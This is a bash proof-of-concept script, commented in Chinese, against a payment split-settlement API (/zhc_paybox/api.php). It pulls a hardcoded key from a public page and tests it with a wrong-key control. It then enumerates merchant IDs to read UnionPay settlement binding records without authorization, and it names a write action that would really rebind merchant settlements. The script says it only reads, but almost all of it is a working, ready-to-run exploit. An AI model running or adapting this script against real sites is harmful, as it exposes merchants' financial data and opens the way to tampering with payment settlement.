#!/usr/bin/env bash
# 支付分账 /zhc_paybox/api.php 硬编码 key 未授权读取商户银联结算绑定信息
# 用法: ./zhc_paybox_split_bind_status_unauth.sh https://<target> [from-to]
# 只读验证。严禁调用 action=split_bind_all（会真实变更商户分账绑定）。
set -u

TARGET="${1:?usage: $0 https://<target> [from-to]}"
RANGE="${2:-1-60}"
CURL=(curl -sS --noproxy '*' --max-time 20 -A 'Mozilla/5.0')

# ---------- 1. 从公开页面提取 key ----------
PAGE="$("${CURL[@]}" "$TARGET/system/jinjian.html")"
if ! printf '%s' "$PAGE" | grep -q 'LKKEY'; then
  echo "[!] /system/jinjian.html 未找到 LKKEY：页面可能被 WAF 替换成首页，或模块不在该路径"
  echo "    页面长度: $(printf '%s' "$PAGE" | wc -c)"
  exit 1
fi

API="$(printf '%s' "$PAGE" | grep -oE "LKAPI[[:space:]]*=[[:space:]]*'[^']+'" | head -1 | sed -E "s/.*'([^']+)'/\1/")"
KEY="$(printf '%s' "$PAGE" | grep -oE "LKKEY[[:space:]]*=[[:space:]]*'[^']+'" | head -1 | sed -E "s/.*'([^']+)'/\1/")"
[ -n "$API" ] || API='/zhc_paybox/api.php'
echo "[+] LKAPI = $API"
echo "[+] LKKEY = ${KEY:0:4}****  (长度 ${#KEY})"

# 静态确认写接口存在（不发请求）
if printf '%s' "$PAGE" | grep -q 'split_bind_all'; then
  echo "[!] 页面 JS 中存在写操作 split_bind_all（&real=1 会真实改绑）—— 本次不执行"
fi

# ---------- 2. 负控 ----------
NEG="$("${CURL[@]}" "$TARGET${API}?key=wrongkey&action=split_bind_status&mer_id=1")"
echo "[*] 负控(wrongkey): $NEG"
case "$NEG" in
  *'invalid key'*) echo "[+] 鉴权确实只依赖 query key" ;;
  *) echo "[!] 负控未返回 invalid key，鉴权模型与预期不符，需复核" ;;
esac

# ---------- 3. 按 mer_id 遍历（只读） ----------
FROM="${RANGE%-*}"; TO="${RANGE#*-}"
for id in $(seq "$FROM" "$TO"); do
  R="$("${CURL[@]}" "$TARGET${API}?key=${KEY}&action=split_bind_status&mer_id=${id}")"
  case "$R" in
    *'"code":0'*|*'"code": 0'*)
      echo "[HIT] mer_id=$id $R"
      ;;
  esac
  sleep 1
done
echo "[*] 完成。判据: code=0 且返回含 cup / inner / self_recv_no / plat_recv_no / status"
